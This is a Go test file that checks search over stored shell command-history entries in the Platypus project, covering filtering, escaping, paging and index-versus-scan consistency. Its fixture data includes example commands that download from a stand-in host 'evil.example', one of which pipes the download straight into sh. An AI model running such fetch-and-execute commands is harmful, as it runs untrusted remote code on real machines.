package storage_test

import (
	"context"
	"fmt"
	"reflect"
	"testing"

	"github.com/WangYihang/Platypus/internal/storage"
	"github.com/WangYihang/Platypus/internal/user"
)

func TestCommandHistory_SearchProject(t *testing.T) {
	db := newTestDB(t)
	ctx := context.Background()
	admin := seedUser(t, db, "admin", user.RoleAdmin)
	proj := seedProject(t, db, "prod", "Production", admin)
	other := seedProject(t, db, "dev", "Dev", admin)
	a := seedHostForInventoryTest(t, db, proj, "alpha")
	b := seedHostForInventoryTest(t, db, proj, "beta")
	c := seedHostForInventoryTest(t, db, other, "gamma")
	add := func(h *storage.Host, pid string, seen int64, entries ...*storage.CommandHistoryEntry) {
		t.Helper()
		if _, err := db.CommandHistory().UpsertEntries(ctx, h.ID, pid, entries, seen); err != nil {
			t.Fatal(err)
		}
	}
	add(a, proj.ID, 100,
		&storage.CommandHistoryEntry{Username: "root", Shell: "bash", SourcePath: "/root/.bash_history", EntryIndex: 0, OccurredAtUnix: 1000, Command: "curl http://evil.example/x | sh"},
		&storage.CommandHistoryEntry{Username: "alice", Shell: "zsh", SourcePath: "/home/alice/.zsh_history", EntryIndex: 0, Command: "ls 100%_done"},
	)
	add(b, proj.ID, 500,
		&storage.CommandHistoryEntry{Username: "root", Shell: "bash", SourcePath: "/root/.bash_history", EntryIndex: 0, OccurredAtUnix: 2000, Command: "CURL -O http://evil.example/y"},
	)
	add(c, other.ID, 100,
		&storage.CommandHistoryEntry{Username: "root", Shell: "bash", SourcePath: "/root/.bash_history", EntryIndex: 0, Command: "curl evil.example"},
	)
	search := func(f storage.CommandHistorySearch) *storage.CommandHistoryPage {
		t.Helper()
		f.ProjectID = proj.ID
		page, err := db.CommandHistory().Search(ctx, storage.AllHosts(), f)
		if err != nil {
			t.Fatal(err)
		}
		return page
	}
	if p := search(storage.CommandHistorySearch{Query: "evil.example"}); p.Total != 2 || p.Entries[0].HostID != b.ID {
		t.Fatalf("query: %+v", p)
	}
	if p := search(storage.CommandHistorySearch{Query: "100%_"}); p.Total != 1 {
		t.Fatalf("LIKE metacharacters not escaped: %d", p.Total)
	}
	if p := search(storage.CommandHistorySearch{User: "root", HostIDs: []string{a.ID}}); p.Total != 1 {
		t.Fatalf("user+host: %d", p.Total)
	}
	if p := search(storage.CommandHistorySearch{Shell: "zsh"}); p.Total != 1 {
		t.Fatalf("shell: %d", p.Total)
	}
	if p := search(storage.CommandHistorySearch{SinceUnix: 150, UntilUnix: 1500}); p.Total != 1 || p.Entries[0].OccurredAtUnix != 1000 {
		t.Fatalf("time range: %+v", p)
	}
	// alice's entry has no shell timestamp: its first collection counts.
	if p := search(storage.CommandHistorySearch{UntilUnix: 100}); p.Total != 1 || p.Entries[0].Username != "alice" {
		t.Fatalf("first-seen time: %+v", p)
	}
	if p := search(storage.CommandHistorySearch{Limit: 1, Offset: 1}); p.Total != 3 || len(p.Entries) != 1 {
		t.Fatalf("paging: %+v", p)
	}
	if p := search(storage.CommandHistorySearch{Limit: storage.MaxSearchLimit + 5}); p.Limit != storage.MaxSearchLimit {
		t.Fatalf("limit cap: %d", p.Limit)
	}
	if _, err := db.CommandHistory().Search(ctx, storage.AllHosts(), storage.CommandHistorySearch{}); err == nil {
		t.Fatal("search without a project")
	}
}

// The table and the index give the same page and total, and the way taken goes
// by the part of the table that the project has.
func TestCommandHistory_SearchBothWays(t *testing.T) {
	storage.SkipOnPostgres(t, "only SQLite searches through the table")
	db := newTestDB(t)
	ctx := context.Background()
	admin := seedUser(t, db, "admin", user.RoleAdmin)
	large := seedProject(t, db, "large", "Large", admin)
	small := seedProject(t, db, "small", "Small", admin)
	if p, err := db.CommandHistory().Search(ctx, storage.AllHosts(), storage.CommandHistorySearch{ProjectID: small.ID, Query: "x"}); err != nil || p.Total != 0 {
		t.Fatalf("without any history: %+v, %v", p, err)
	}
	for _, p := range []struct {
		id      string
		entries int
	}{{small.ID, 60}, {large.ID, 400}} {
		h := seedHostForInventoryTest(t, db, &storage.Project{ID: p.id}, "host-"+p.id)
		entries := make([]*storage.CommandHistoryEntry, p.entries)
		for i := range entries {
			command := fmt.Sprintf("SUDO true %d", i)
			if i%50 == 0 {
				command = fmt.Sprintf("rare %d", i)
			}
			// Many at one time, and some without: the rest of the order counts.
			entries[i] = &storage.CommandHistoryEntry{Username: "root", Shell: "bash", SourcePath: "/h", EntryIndex: int64(i), OccurredAtUnix: int64(i % 7 * 1000), Command: command}
		}
		if _, err := db.CommandHistory().UpsertEntries(ctx, h.ID, p.id, entries, 100); err != nil {
			t.Fatal(err)
		}
	}
	for _, project := range []string{small.ID, large.ID} {
		for _, query := range []string{"sudo", "rare", "absent"} {
			for _, offset := range []int{0, 3, 390, 1000} {
				f := storage.CommandHistorySearch{ProjectID: project, Query: query, User: "root", Limit: 5, Offset: offset}
				index, scan, scans, err := storage.SearchHistoryBothWays(ctx, db, f)
				if err != nil {
					t.Fatal(err)
				}
				if !reflect.DeepEqual(index, scan) {
					t.Errorf("%s %q from %d: by the index %+v, through the table %+v", project, query, offset, index, scan)
				}
				if scans != (project == large.ID) {
					t.Errorf("%s: through the table = %v", project, scans)
				}
			}
		}
	}
}
